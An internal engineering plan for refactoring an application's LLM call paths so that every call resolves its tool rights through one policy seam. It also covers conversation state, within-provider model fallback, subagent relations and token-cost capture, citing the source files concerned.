# LLM / model / rights / conversation refactor

**Status:** plan, not started. Nothing in here has been implemented yet.

**Date:** 2026-10-01
**Baseline:** 2061 passed, 62 skipped, 0 failures

This document reconciles the time-awareness work (`notes/time-aware-current-state.md`)
with a full review of llm, tools, skills, conversations and model selection.

Every claim below was verified against the source, with file:line citations.
Where an earlier belief turned out to be wrong, it is called out rather than quietly
dropped.

---

## The one-paragraph version

The design is **complete, documented, tested — and unwired**. This is not a
rewrite; it is a wiring problem. Seven complete subsystems exist that no
production code path actually uses. There are five different ways an LLM call
gets made in this codebase and only one of them is policy-governed. The fix is
to build a single seam where every LLM call resolves its rights in exactly one
place, then route everything through it.

---

## Part 1 — What the review found

### 1.1 Your premises, checked

Several beliefs that informed the original design turned out to be wrong in ways
that change what needs doing.

| Belief | Reality |
|---|---|
| `data/model_profiles.json` holds model profiles | It's a **probe cache** — what the startup probe *discovered*. Real profile definitions live in `config/app.yaml` under `models:`. Two different concepts, confusingly named. |
| There are 2 paths to call an LLM | There are **5 wirings**, only **1** policy-governed (see 1.2) |
| There's a model-selection algorithm | `get_model_for_plan` is a **two-line lookup**. Nothing weighs tools-needed, vision, cost or availability. `ProcessingTier` is inert — `COMPLEX` and `STANDARD` both fall through to the same route. |
| A model switch means acquiring a new provider conversation | **No provider conversation IDs exist.** Every provider goes through the OpenAI-compatible SDK and history is already normalised to `{role, content}` in SQLite. |
| Cost tracking exists | **None.** `response.usage` is discarded entirely. The motivating example — plugin returns USD, synthesis converts to CAD — has no substrate. *(Now implemented — see Phase 7.)* |
| Plugin tool policy is enforced | **Entirely dead.** `PluginToolPolicy.filter_tools` has zero production callers. `tools_allowed` is self-documented in the source as *"effectively a placebo."* |

**Consequence for planning:** your own framing said "2 paths, keep analysis and
synthesis separate." That's still the right instinct about *rights* — analysis
and synthesis should be independently configurable. But the *implementation*
problem is bigger than merging two things, because three other paths are quietly
bypassing all policy.

### 1.2 There are five LLM wirings, not two

| Caller | How it calls the LLM | Policy actually honoured |
|---|---|---|
| analysis | raw `llm.generate()` — `src/query/action_classifier.py:205` | **none** — no `LLMPermissionRequest` is even constructed |
| synthesis | bypasses `llm_call` — `src/response/generator.py:462` | route allow-list only |
| orchestrator | through `llm_call` — `src/main.py:1917` | full cascade — but tools hard-off (`requested_tools=[]`) |
| image describe | raw `ChatAgent` — `src/ingestion/image_enrich.py:251` | **nothing** — bypasses the capability resolver and every `ingestion_plugins.json` setting |
| `plugin_llm_call` | no-op logging wrapper — `src/llm/llm_call.py:653` | *documented* as enforcing; enforces nothing |

Two consequences worth being explicit about:

- The **user-facing chat answer goes through the synthesis path**, which bypasses
  `llm_call` entirely. So the whole policy cascade in `llm_call` does not govern
  the answers you actually read.
- The analysis route is configured `tools.allowed: ["*"]` in `app.yaml:140`, but
  because it never constructs a request, **that setting governs nothing.** The
  analysis stage being tool-free is a deliberate design point — but it's currently
  a *side effect* of bypassing the layer, not something the code says.

### 1.3 The dead code is the diagnosis, not the disease

Every item below was confirmed by a zero-caller grep. Listing them because each
one is a clue:

| Dead thing | Where | Why it matters |
|---|---|---|
| `plugin_llm_call` | `llm_call.py:653` | Documented in `PLUGIN-GUIDE.md` as *the* way for plugins to call the LLM. It does nothing. |
| `PluginToolPolicy.filter_tools` / `to_permission_request` | `tool_policy.py:122`, `:184` | The plugin policy layer. `ingestion_plugins.json`'s `tools` block is a user-facing promise the runtime never keeps. |
| `SkillSession` | `src/skills/session.py:42` | Fully built, fully tested, **never constructed** anywhere in production |
| `TimeState` | `src/llm/time_awareness.py:278` | Same — built and tested, nothing constructs one |
| `run_orchestrator_checkins` | `main.py:1926` | So `check_in()` never fires. `ORCHESTRATOR-DESIGN.md:1123` marks it `[x]` — it isn't. |
| `ResponseGenerator.generate_with_tools` | `generator.py:729-828` | No caller. Also uses a *different* model route than the live path. |
| `models.tools` route | `app.yaml:173-180` | No production caller passes `tools=`, so this route governs nothing |
| `session_ttl` config key | `config.py:363`, `app.yaml:70` | Parsed, never read. The real value is a hardcoded `DEFAULT_TTL = 3` |
| `self.chat_history` | `main.py:686` | Appended to at `:708`, never read |
| `ConversationWithMemory` | `llmrequest.py:389-423` | No references |
| `src/query/analyzer.py` | imported `main.py:16` | Imported, never instantiated (needs confirmation at deletion time) |

### 1.4 On the `session_ttl` note specifically

The note says: *"SkillSession / session_ttl: 3 remains inert — generator.py is
per-answer with no turn-scoped state."*

**The conclusion is right. The mechanism is wrong on both counts**, and the
accurate version matters for planning:

1. It's not inert because `generator.py` is per-answer. That's only true of the
   *synthesis* path. The *agent tool* path (`llm_call.py:565-594`) is fully wired
   and **would** honour a session.
2. `generator.py` being per-answer is a *consequence*, not the cause. The cause is
   that **nothing constructs a `SkillSession`** — `main.py:1903` hardcodes
   `skill_session=None`.

There's also a hard structural blocker, which is the real finding here:

```python
# src/conversation/service.py:9
Responder = Callable[[str, list[dict[str, str]]], str]
```

That signature has **no parameter through which per-conversation state can
cross**. Both `SkillSession` and `TimeState` are blocked by it. Three separate
docstrings assert "the conversation layer owns the instance" — and
`src/conversation/` contains no reference to either class.

### 1.5 Two live policy-semantics inversions

These are traps that will bite the moment the layers are unified:

| Config | Model layer (`config.py:912-918`) | Plugin layer (`tool_policy.py:109-112`) |
|---|---|---|
| `allowed: []` | **no tools** | **ALL tools** |
| `allowed: ["*"]` | **everything** | **zero** (filters for a tool literally named `*`) |

Exact opposites. And the sting: `config.py:911-918` contains a comment warning
about precisely this bug — *"a bare truthiness check would collapse an explicit
`allowed: []` into None, silently granting every tool"* — and `tool_policy.py`
then reintroduced it.

### 1.6 What the tool-calling fallback actually is

Worth being precise, because it's easy to mistake for model substitution:

- `text_routing_fallback` / `text_execution_fallback` are a **wire-format**
  fallback. Same model; it emits tool calls as a JSON text envelope instead of
  using the native `tool_calls` array.
- There is **no model substitution anywhere.** When a model can't do what's
  needed, `_check_capabilities` (`llm_call.py:334-370`) explicitly **does not
  raise** — it logs an ERROR and lets the call proceed. The user gets a silently
  degraded answer.

---

## Part 2 — The design

### 2.1 Target

> **One seam.** Every LLM call resolves its rights in exactly one place.

### 2.2 The conversation abstraction (your SuperConversation, split)

You proposed one object anchoring time + history + model-switch context. I'd
split it, because those concerns divide cleanly along a durability line:

**Durable `Conversation`** — lives as long as the conversation:
- identity (`conversation_id` = `f"{profile_id}:{channel}:{channel_conversation_id}"`,
  `src/conversation/store.py:95`)
- message history
- `started_at`
- resolved timezone
- the `SkillSession` and `TimeState` objects that already exist

Owned by `ConversationService`. One per conversation. **Never a module singleton** —
that's the rule both existing docstrings already state.

**Ephemeral `TurnContext`** — assembled per request, discarded after:
- resolved model route
- resolved tool set
- system-prompt pieces
- history window
- time header

**Why the split matters:** a subagent needs to know *when it started* and *what it
may do*. It does not need the whole transcript. Handing a subagent a full
`Conversation` reintroduces exactly the weight problem the split was meant to
remove.

### 2.3 The rights model — the actual gap

The missing piece isn't the algebra. It's the **third input**. Today only two
exist:

| Input | Exists? | Where |
|---|---|---|
| `grants` / `denies` — user config | ✅ | `app.yaml: models.<route>.tools` |
| `caps` — what the model can do | ✅ | probe ∩ YAML |
| `needs` — what the calling code requires | ❌ **does not exist** | — |

**No code anywhere declares what it requires.** `ingestion_plugins.json`'s `tools.disallowed`
looks like a needs declaration, but it's denials-only, read by nothing, and
inverts semantics.

So the gap is to add `needs` and reduce the three to one function:

```
rights = needs ∩ grants ∩ caps ∩ ¬escape_hatches
```

> The fourth term was added by **Part 9**: a named capability and a shell escape
> hatch are not the same kind of thing, and a set intersection over names cannot
> tell them apart.

### 2.4 Subagents and conversation relations

Your three options map cleanly onto an enum:

| Relation | Shared history | Result returns to caller | Clock |
|---|---|---|---|
| **CONTINUES** | yes | yes | shared, advances |
| **SIDE** | no | **no** | inherits start time + timezone |
| **NEW** | no | no | fresh, from launch |

The SIDE case is the "Jim said when we book a flight, he wants a window seat"
example — it learns something durable but doesn't add to the conversation
transcript. **SIDE has no existing equivalent** and is the genuinely new
capability. It probably should write to `memory.json`, since that's what makes
that fact useful later — but that's an open question.

Access is restricted to **plugins and orchestrators**. That's your explicit
security boundary: a user who doesn't trust a plugin disables it. No separate
per-plugin trust tier needed.

### 2.5 Model fallback — your design, validated

Your proposal was better than what I'd initially suggested. Walking
`app.yaml:models` filtered to the current provider, then picking the first that
satisfies the need. Two traps, both verified against the real config:

**Trap 1 — same-model infinite non-progress.**

```yaml
analysis:   # app.yaml:134
  provider: "ollama"
  model: "mistral"
tools:      # app.yaml:176
  provider: "ollama"
  model: "mistral"     # ← same model, different route
```

Walking the list without skipping same-model candidates lands on the *identical
model* through the other route, forever. The walk must skip any candidate whose
`(provider, model)` matches the failing one.

**Trap 2 — the capability data is partly fabricated.**

`data/model_profiles.json` has **3 of 5 entries with `probe_failed: true`**:

| Model | `probe_failed` | Claims |
|---|---|---|
| `google/video-api` | ✅ yes | all false |
| `ollama/neural-chat` | ✅ yes | all false |
| `ollama/qwen2.5vl:7b` | ✅ yes | **`vision: true`** ← claims a capability it failed to verify |
| `ollama/mistral` | no | tools: true |
| `ollama/qwen3.5:latest` | no | tools + vision |

Capability-driven fallback would be making decisions on that. Re-probing has to
come first.

Also worth knowing: only `video` is a different provider (`google`), so
within-provider fallback can never reach it. That's fine — but the error message
needs to say so rather than reporting a generic failure.

---

## Part 3 — The plan

7 phases. Each is independently verifiable.

### Phase 0 — Make the code honest (no behaviour change)

*Land this alone. Everything after is riskier until the dead code is gone.*

**0.1 — Delete verified dead code.** Each item confirmed by a zero-caller grep;
quote the result in the commit message.
- `plugin_llm_call` (`llm_call.py:653`) + references in `docs/PLUGIN-GUIDE.md`,
  `docs/ARCHITECTURE.md:216`
- `run_orchestrator_checkins` (`main.py:1926`) — makes `check_in()` live again.
  Requires a decision on `ORCHESTRATOR-DESIGN.md:1123`, which claims it's done.
- `ResponseGenerator.generate_with_tools` (`generator.py:729-828`)
- `self.chat_history` (`main.py:686`)
- `ConversationWithMemory` (`llmrequest.py:389-423`)
- `src/query/analyzer.py` — confirm no `.analyze()` call before deleting
- The `models.tools` route (`app.yaml:173-180`) — revisit in Phase 3

**0.2 — Fix the `get_tools_route` string-compare bug.** `model_router.py:203-204`
detects "fell through to default" by comparing against hardcoded
`ollama/llama3.1`. A user who legitimately configures that exact pair gets
silently redirected to `analysis`. Use an explicit sentinel.

**0.3 — Fix the `text_tool_calls` inconsistency.** `llm_call.py:607` uses
`execution_fb`, but `:625` reuses `routing_fb` in the single-phase branch. A model
that routes natively but executes via envelope loses tool calling entirely there.

**0.4 — Surface or delete `session_ttl`.** Parsed at `config.py:363,1042`, read
by nobody; effective value is hardcoded `DEFAULT_TTL = 3`. Either wire it (Phase 1)
or delete the key. If you touch config: **`app.yaml` and `app.yaml.sample` must
change together** — that drift has bitten repeatedly.

**0.5 — Fix the two policy-semantics inversions** (section 1.5). Phase 3 solves
this for free if the layers unify; otherwise fix now with tests both ways.

**0.6 — Re-probe the 3 failed profiles.** Phase 4 depends on this data.
Until re-probed, a failed probe should mean **unknown**, not **all false**.

**0.7 — Fix actively misleading docs.**
- `LLMPermissionRequest` documents 6 fields; there are 11 (`modality.py:110-127` vs `:128-145`)
- `SkillDoc.to_dict` claims "name + description" but returns `instructions` (`library.py:74-76`)
- The "6-level cascade" (`tool_policy.py:7-16`) is really 5 filters under two
  conflicting numbering schemes

**Verify:** full suite green; record the new baseline.

---

### Phase 1 — Conversation and TurnContext

*The structural enabler. Unblocks Phases 2–5 and the outstanding time-awareness work.*

**1.1 — Widen the blocker.** `service.py:9`'s `Responder` signature can't carry
per-conversation state. Introduce a context object; keep a compatibility shim.

**1.2 — Add the durable `Conversation`** (section 2.2). Populate lazily rather
than holding every conversation in memory.

**1.3 — Add the ephemeral `TurnContext`.**

**1.4 — Wire `SkillSession` and `TimeState` for real.** This is the
highest-value single change in the whole plan. Both are complete and tested;
`main.py:1903,1910` hardcode `None` and `generator.py:415-417` passes a literal
`None`. Wiring them makes the `[note: last turn was 4m12s ago]` behaviour real
and makes skill-session TTL mean something.

**1.5 — Feed `session_ttl` from config** (or delete it per 0.4).

**1.6 — Fix the dead timezone override.** `llm_call.py:397` calls
`resolve_local_tz()` with **no arguments**, so the `memory_store` parameter at
`time_awareness.py:95` is unreachable — **a user-set timezone never reaches the
`[now: ...]` header.** Resolve the timezone once (at startup, from config +
memory.json) and pass the resolved name down. This also collapses three
disagreeing Windows→IANA maps (`time_awareness.py:143`, `main.py:260`,
`microsoft/calendar_sync.py:126`) into one.

**Verify:** conversation state persists across two turns; skill session activates
and expires after N turns; elapsed header appears from turn 2 onward; a configured
timezone reaches the header.

⚠️ **Testing trap:** `tests/conftest.py` has an **autouse** `_freeze_clock`
fixture. Elapsed-time assertions pass *vacuously* under it — you must call
`use_real_time()` or use offset mode, or you're testing nothing.

---

### Phase 2 — One LLM path

*The core simplification. Highest-risk phase.*

**2.1 — Route analysis through `llm_call`** with no tools. Keep it tool-free (a
deliberate design point) but make that explicit in the request rather than a side
effect of bypassing the layer.

**2.2 — Route synthesis through `llm_call`.** The largest single change.
`generator.py:462` bypasses it, duplicating:
- time header stamping (`:415-417`)
- the enabled-flag (`:418-421`)
- system-prompt assembly (`:422-459`)
- tool resolution (`:296-350`)
- `load_skill` stripping (`:430-447`)

Keep synthesis-specific concerns — `_format_context`, `_ensure_citations`,
`_SYNTHESIS_GROUNDING` — as **inputs** to the shared path, not a fork of its
machinery.

**2.3 — Route `image_enrich.describe_image` through `llm_call`.** It builds a raw
`ChatAgent`, bypassing the capability resolver and every `ingestion_plugins.json` setting.

**Verify:** existing per-path tests still pass. Add tests asserting analysis and
synthesis now construct an `LLMPermissionRequest`.
`test_generator_synthesis_prompt.py` must still pass — it pins
`_SYNTHESIS_GROUNDING` in both branches.

---

### Phase 3 — Rights: needs ∩ grants ∩ caps

**3.1 — Add the missing third input.** No code anywhere declares what it needs
(section 2.3). Note `needs` has **two kinds**, not one — a *named capability* and
an *escape hatch* — and only named needs may be satisfied by a skill. See
**Part 9.6**.

**3.2 — Implement the algebra in ONE function** — the single authority. Default:

```
rights = needs ∩ grants ∩ caps ∩ ¬escape_hatches
```

Code-declared needs are a hard ceiling, so a config typo can never grant a tool
the code was never written for. The `¬escape_hatches` term is added by **Part 9**
— a named tool and a shell hatch are not the same kind of thing, and a set
intersection over names cannot tell them apart. The hatch is a **binary per-caller
grant**; there is no `commands:` sub-key (Part 9.5).

⚠️ **This is the one open decision — see Part 4.** The algebra is isolated here
deliberately so switching to an `extendable`-opt-in variant is a one-line change.

**3.3 — Add loud diagnostics.** When `needs` names a tool that `grants` denies or
`caps` can't provide, **report it to the user** instead of silently dropping it.

This is orthogonal to the algebra and arguably the more valuable half. Silent
degradation is the root cause of most dead code found in this review: today a
plugin needing a tool you denied just loses it, with no signal anywhere.

**3.4 — Add a real tool registry: `register_tool()`.** Today `_TOOL_DEFS`
(`agent_tools.py:900`) is a module-level list literal — a plugin can only
contribute a tool by editing core source.

**Prefer this over shell access whenever possible.** When a CLI is genuinely
required, the preferred shape is a **code plugin that hardcodes the argv** so the
model never supplies a command string — that removes the injection surface rather
than filtering it (**Part 9.4, option 2**). The only shell option is a **binary**
`run_command` grant: all of the OS, or none (**Part 9.5**).

**3.5 — Rename or delete `PluginToolPolicy.tools_allowed`,** self-documented at
`tool_policy.py:53` as "effectively a placebo". Shipping a field that does nothing
is how this confusion started.

**Verify:** table-driven tests over the algebra — absent / empty / wildcard /
named allow and deny lists, crossed with needs-present/absent and
caps-available/unavailable. Assert a denied-but-needed tool produces a visible
diagnostic.

---

### Phase 4 — Capability-aware selection and fallback

**4.1 — Make selection need-aware.** `get_model_for_plan` is a two-line lookup.
`ProcessingTier` is inert; `ModelRoute.tier` is read only for logging
(`image_enrich.py:167`).

**4.2 — Implement the within-provider fallback walk** (section 2.5), with the
same-model skip.

**4.3 — Make the mismatch loud.** Today `_check_capabilities` documents that it
**does not raise**. Preferred: substitute within provider; if no candidate
exists, **surface the error to the user** rather than degrading quietly.

**4.4 — Distinguish "capability unknown" from "capability absent."** Today a
missing key is `False`, so an unreachable Ollama is indistinguishable from a model
that genuinely lacks vision — fail-closed *and* silent. A tri-state
(`True`/`False`/`Unknown`) is the prerequisite for meaningful fallback.

**4.5 — Fix the `_synthesis_model` / `_synthesis_route` divergence.**
`generator.py:264-274` vs `:284-294`. `_generate_with_calculate` uses **both**
(`:365` for tools, `:377` for the model), so schemas and model can come from
different routes.

**Verify:** a route with `tools_enabled: false` resolves to a tools-capable sibling
in the same provider; the same-model trap is skipped; an unsatisfiable need
surfaces a visible error.

---

### Phase 5 — Subagents with conversation relations

**5.1 —** Add the subagent API with CONTINUES / SIDE / NEW.
**5.2 —** Plugins and orchestrators only — the trust boundary.
**5.3 —** Map existing behaviour: orchestrator ≈ CONTINUES, `image_enrich` ≈ NEW.
SIDE is the new capability. Decide whether a SIDE result writes to `memory.json`.
**5.4 —** Decide how a plugin declares subagent needs. The vision/speech/video
routes exist in config (`app.yaml:196-219`) but nothing routes to them by
capability today.

**Verify:** each relation end-to-end — a SIDE call's tool results never appear in
the parent conversation; a NEW call starts a fresh clock, a CONTINUES call advances
the shared one.

---

### Phase 6 — Structured history and reconciliation

*User decision: persist tool history, strip on model change.*

**6.1 — Stop flattening history into prompt text.** `_format_history`
(`generator.py:552-557`) renders `history[-6:]` at 500 chars each into a
`"Recent conversation:"` block — a silent cliff, no config key, no logging.
`_build_payload` (`llmrequest.py:217-226`) already handles a structured message
list correctly and is simply never given one; both production call sites pass
`None`.

**6.2 — Persist tool calls and results.** The `messages` table
(`store.py:62-69`) constrains `role` to user/assistant. Add tool roles **plus a
record of which model produced each message** — there's currently no model column,
so a model switch is invisible.

**6.3 — Implement the reconciliation you chose:** on a model switch, drop tool
turns the new model cannot interpret rather than replaying them. This is the
answer to *"you have tools x,y,z, and then switch to a model that doesn't."*

**6.4 — Make `history_out` meaningful.** It's returned everywhere and discarded
at both call sites. Fixing 6.1 enables real multi-turn state and restores prompt
caching — the `[now: ...]` header is already placed to preserve it
(`llm_call.py:487-489`), but the history block currently defeats it.

**Verify:** a tool call in turn 1 is visible as context in turn 2; a model switch
drops tool turns and keeps text turns.

---

### Phase 7 — Usage and cost capture ✅

*DONE. Tokens are captured and attributable per workflow instance.*

**7.1 — Capture `response.usage`.** `ChatAgent.run` read it and discarded it
(`llmrequest.py:272`); `prompt_tokens` / `total_tokens` appeared nowhere in
`src/`. `SkillUsageRecorder` (`skills/usage.py:38`) records only *that* a
skill ran — no tokens, no cost, no duration.

**7.2 — Thread usage out.** Implemented as a **side channel**, not a changed
return contract. `ChatAgent.run` is called in six places and returns a 2-tuple
every one of them destructures; widening it to a triple would ripple for data
most callers discard. `src/llm/usage.py` records to a process-wide
`UsageStore` instead — which also captures the *four* LLM wirings that never
pass through `llm_call` (image enrichment, skill extraction, the analysis
classifier, the vision path), exactly the paths a return value would miss.
The return contract is unchanged.

**Attribution is per instance, as Gap 2 requires.** `UsageStore` keys totals
by a caller-supplied `usage_scope`, so the question "what did *this* research
cost" is answerable and not just "what has this app cost today". Scope and
label travel on `LLMPermissionRequest` (as `usage_scope` / `usage_label`),
the same way `requested_tools` does, and `SubagentRunner.run` accepts a
`usage_scope` so a multi-step orchestrator can be costed as a unit.

**7.3 —** The substrate the buy-an-X example needs now exists. Cost is
*derived* from tokens, never primary: `estimate_cost` returns `None` for an
unpriced provider rather than `0.0`, because a report that shows $0.00 for an
unknown vendor reads as "free" and gets trusted.

Three things the implementation surfaced:
- **`reported` is not `0`.** Several OpenAI-compatible servers return
  `usage: null`. Flattening that to "zero tokens" books an *unmeasured* call
  as a *free* one, so `TokenUsage.reported` carries the distinction and
  `summary()["usage_reported"]` surfaces it.
- **`ChatAgent` never stored `provider`.** Found by running against live
  Ollama: every record raised `AttributeError` and was swallowed by the
  recording guard, so usage was silently never captured in production while
  every hand-built fixture passed. Fixed; pinned by a test that constructs a
  real `ChatAgent`.
- **Usage kwargs must be filtered per caller signature.** Passing
  `usage_scope` unconditionally raised `TypeError` in duck-typed routers
  (plugins, test doubles) — and because the skill-routing phase swallows
  exceptions, the failure was *silent*: routing degraded to single-phase and
  skills quietly stopped being selected. `usage_kwargs_for` filters per
  keyword; a bare `**kwargs` signature is treated as narrow, since a mock
  reporting a catch-all while forwarding to a narrower callable cannot be
  told apart by introspection.

**Verify:** a live Ollama call records 15 input / 119 output tokens against
`ollama/qwen3.5`, cost `$0.00` correctly marked *known* — reconciling with
provider reporting. A tool loop accumulates all its provider calls into one
record, and usage is still recorded when the turn raises. 42 tests.
Durability is deliberately absent (in-process, like `SkillUsageRecorder`);
persistence belongs behind `drain()` if it is ever wanted.

---

## Part 4 — Decisions

| Decision | Status |
|---|---|
| **Conversation splits** into durable `Conversation` + ephemeral `TurnContext` | ✅ decided |
| **Tool history is persisted**, and tool turns stripped when the new model lacks that tool | ✅ decided |
| **Model fallback walks `app.yaml:models` within the current provider** | ✅ decided — validated against real config, with the same-model skip and failed-probe caveat |
| **Rights model default: `needs` is a hard ceiling** (`needs ∩ grants ∩ caps ∩ ¬escape_hatches`) **+ loud diagnostics** | ⚠️ **deferred** — see below |
| **Subagent access limited to plugins and orchestrators**; disabling a plugin is the trust control | ✅ decided |
| Out of scope: multi-user auth, config UI, rewriting the vacation orchestrator | ✅ decided |

### The one open question — rights model

> *"I need to explore this further."* — deferred by you, so here it is worked
> through rather than decided.

Three inputs, and the question is what config is allowed to do relative to what
code declares it needs.

**Scenario:** the `music` plugin needs `read_file` to find MP3s. You've configured
`analysis.disallowed: [write_file, clipboard]`. The `tools` route is `["*"]` minus
`write_file, delete_file`.

| Option | Result | Failure mode |
|---|---|---|
| **A. `needs` is a ceiling** | `read_file` only | Config can never hand the plugin something it wasn't written for |
| **B. `extendable` opt-in** | `read_file` + whatever config grants | Plugin must declare it's OK to be extended |
| **C. Config always adds** | `read_file` + every tool not denied | A typo in `app.yaml` hands a plugin `delete_file` |

**Your own framing suggested B** — *"a code stage or plugin should define what it
needs, and then the user config can add to that."* But you also said *"if the user
has total override power, then config can break things,"* which rules out C.

The plan assumes **A + loud diagnostics**, with the algebra isolated in step 3.2 so
moving to **B is a one-line change** — just the intersection step.

**The diagnostics half is worth taking regardless of which you pick.** When a
plugin needs a tool you denied, today it silently loses it. That silence is the
root of most dead code found in this review.

**If you pick B**, the shape is: `needs` is the default ceiling; a plugin that
sets `extendable: true` lets config add beyond its declared needs. That gives you
the "allow file-writing on top of…" case without a global hole.

---

## Part 5 — Relevant files

| File | Why it matters |
|---|---|
| `src/conversation/service.py` | The `Responder` signature at `:9` is **the** structural blocker |
| `src/conversation/store.py` | Schema `:46-77` needs tool roles + a model column (Phase 6) |
| `src/main.py` | `_orchestrator_llm_call:1868` hardcodes `skill_session=None, time_state=None` at `:1903,1910`; `chat_history:686` dead; `run_orchestrator_checkins:1926` dead |
| `src/llm/llm_call.py` | Path A choke point. `resolve_local_tz()` with no args at `:397`; `_check_capabilities:334-370` doesn't raise; calls at `:597,620` |
| `src/response/generator.py` | Path B, bypasses `llm_call` at `:462`; `_format_history:552-557`; dead method `:729-828`; `_synthesis_model:264` vs `_synthesis_route:284` |
| `src/llm/agent_tools.py` | `_TOOL_DEFS:900` is a literal with no `register_tool()`; `resolve_agent_tools:1436` |
| `src/llm/model_router.py` | `get_model_for_plan:207`; `get_tools_route:203` string-compare bug; two `generate_with_tools` (`:51`, `:224`) |
| `src/llm/modality.py` | `ModelRoute.effective_tools:50`; wildcard collapse `:75`; `LLMPermissionRequest:104` |
| `src/llm/capability_resolver.py` | `_intersect:551` "disabled wins"; `_PROBE_MAX_AGE_DAYS:71`; no tri-state |
| `src/plugins/tool_policy.py` | `filter_tools:122` / `to_permission_request:184` dead; `[]` and `["*"]` inversions at `:109-112`, `:167-177` |
| `src/llm/time_awareness.py` | `resolve_local_tz:95` unreachable params; `TimeState:278` unwired |
| `src/skills/session.py` | `SkillSession:42`, `DEFAULT_TTL:37` unwired |
| `src/scheduler/system_events.py` | `SystemEventRunner:50`; basis for future `schedule_followup` |
| `config/app.yaml` **and** `.sample` | `models:` at `:116-221`. **Both must change together.** |
| `data/model_profiles.json` | A probe **cache**, not profile definitions. 3 of 5 entries `probe_failed` |

---

## Part 6 — Verification

1. Full suite after every phase; record the count as the new baseline.
   Current: **2061 passed / 62 skipped**.
2. `python -m py_compile` on every touched file before running tests.
3. **Phase 0:** run a grep-based dead-code check *before* each deletion; quote the
   result in the commit message.
4. **Phase 1:** turn-2 tests for elapsed time and skill TTL. Beware the autouse
   `_freeze_clock` fixture — elapsed assertions pass vacuously under it.
5. **Phase 2:** assert each of the five call paths now constructs an
   `LLMPermissionRequest`.
6. **Phase 3:** table-driven algebra tests.
7. **Phase 4:** same-model-skip test (the `analysis`/`tools` = `mistral` trap) and
   an unsatisfiable-needs test asserting a visible error.
8. **Phase 6:** model-switch test asserting tool turns drop, text turns survive.
9. **Config tool names are not validated against the registry** — an unrecognised
   name is silently ignored, so a typo makes a deny-list *look* like it's working.
   New tool on a route ⇒ update that route's allow-list **and**
   `tests/test_tool_policy_config.py::TestToolNamesAreRegistered`.
10. **Manual:** confirm the `[now: ...]` header shows the configured timezone, the
    elapsed note appears from turn 2, and `write_file` cannot reach a plugin that
    didn't declare it.

---

## Part 7 — Further considerations

1. **Probe reliability gates Phase 4.** Three of five profiles failed their probe,
   and `qwen2.5vl:7b` reports `vision: true` despite failing. Fallback decisions on
   that data will be wrong in ways that are hard to diagnose. Consider making an
   unknown capability a startup warning.

2. **Phase 2 is the highest-risk step** and can be split three ways if you want
   smaller bets: analysis first (smallest, 2.1), then `image_enrich` (2.3), then
   synthesis (2.2, the large one). Each is independently verifiable.

3. **The dead code is a symptom, not the disease** — seven complete subsystems are
   unwired. If Phases 1–3 land, re-audit before Phase 6; the reconciliation design
   may change once history is structured rather than flattened.

4. **Two small traps for whoever reads this next:** `skills.sample/` is not a
   configured root and will silently never load; `analysis`'s config comments deny
   `write_file` by citing a non-existent tool name `file_write` (the real tool is
   `write_file`).

5. **Keep analysis and synthesis rights separate** — that part of the original
   design is sound and worth preserving. They should be independently configurable
   *and* both flow through the same seam. The problem was never the separation; it
   was that separation was implemented as a bypass rather than as configuration.

---

## Part 8 — Forward-looking: what the roadmap implies

Added 2026-10-01. No code here has been written; this section records context so
future plans don't have to rediscover it, and flags three places where the plan
above is **underspecified** as a result.

### 8.1 The roadmap

- **Many more plugins and orchestrators**, including multi-step, human-in-the-loop
  workflows. The worked example: *"I want to buy a X"* →
  research models/features → narrow down → evaluate reviews → **user picks one** →
  find stores and best prices.
- **Rich modalities**: video, TTS, speech recognition.
- **More communication paths**: today Gradio + email; Gmail/Outlook adapters
  already exist but more are planned.

### 8.2 What that implies — the example step by step

The buy-an-X workflow is the useful stress test, because **its steps need
different things from each other**:

| Step | Nature of the LLM call | Likely needs |
|---|---|---|
| research models/features | broad reading, many sources | web search, cheap fast model |
| narrow down | comparison reasoning | cheap model, maybe no tools |
| evaluate reviews | judgement over text | cheap-ish, longer context |
| **user picks** | — | **no LLM call; a human gate** |
| find stores + best prices | retrieval + arithmetic | web search, vision (product images), `calculate` |

Three consequences:

1. **Different steps want different models AND different rights.** A single
   orchestrator invocation spanning all five needs at least two distinct capability
   profiles. So the `needs` input (Phase 3) can't be a per-plugin attribute —
   it must be **per call**, chosen by the step.
2. **There is a human gate in the middle.** The workflow must suspend, persist,
   and resume. That's a lifecycle concern the current `Conversation` concept does
   not cover — see 8.4.
3. **Some steps want tools, some don't.** `narrow down` probably wants none.
   That is fine and desirable, but it means the tool set is a *step* property, not
   an orchestrator property.

### 8.3 ⚠️ Three gaps in the plan above

These are places where Part 3 is genuinely underspecified, not merely optimistic.

**Gap 1 — `needs` is specified as per-plugin. It must be per-call.**

Phase 3.1 says the missing input is "what the calling code requires," and Phase 5.4
asks "how a plugin declares subagent needs." For a multi-step orchestrator that's
the wrong granularity — every step in the buy-an-X example differs. `needs`
belongs on the **request**, the way `requested_tools` is today, with the
*default* for a plugin being its floor. A step overrides upward-narrowing only.

*Doesn't change the Phase 3 algebra — `rights = needs ∩ grants ∩ caps` holds
exactly. Only the declaration site changes.*

**Gap 2 — Phase 7 (cost) is load-bearing, not optional.** ✅ *Addressed.*

I originally scheduled it last as "mostly independent." That was wrong in light
of this roadmap. The buy-an-X example *starts from* cost, and a five-step
orchestrator could make 20+ LLM calls. Two implications:

- Usage must be attributable **per workflow instance**, not just globally — the
  question is "what did *this research* cost", not "what has this app cost".
  ✅ Done: `UsageStore` keys totals by `usage_scope`, which travels on
  `LLMPermissionRequest`.
- Phase 7's return-contract change (~6 call sites) should happen **before** the
  orchestrators that depend on it, not after. ✅ Avoided rather than sequenced:
  the return contract was left alone entirely (side-channel recording), so this
  no longer gates the orchestrators.

**Gap 3 — `text_tool_calls` fallback is per-*route*, but a workflow uses several
routes.** Phase 0.3 fixes an inconsistency within one route. But a step running on
the `speech` route and a step on `synthesis` each need their own envelope decision
— and today `get_routing_flags(route_name)` is keyed by route, which is right. The
new thing needed is: **a step must be able to declare that it cannot use tools
at all**, and the fallback walk (Phase 4) must treat "no tools" as a legitimate
need rather than a capability failure to substitute around.

### 8.4 Workflow instances are NOT conversations

Worth naming explicitly, because the temptation will be to reuse `Conversation`.

Different lifecycles:

| | Conversation | Workflow instance (orchestrator run) |
|---|---|---|
| Duration | days-to-weeks | minutes to hours |
| Driven by | user sending messages | the workflow's own steps |
| Can suspend? | no | **yes** — at the human gate |
| Advances by | a new inbound message | a step completing |
| Identity | `profile_id:channel:channel_conversation_id` | run id |

A `Conversation` is keyed by the human. An orchestrator run is keyed by itself.
Collapsing them would mean a 20-minute research workflow inherits an unbounded
chat history it never asked for — and a human gate would have nowhere to resume
into.

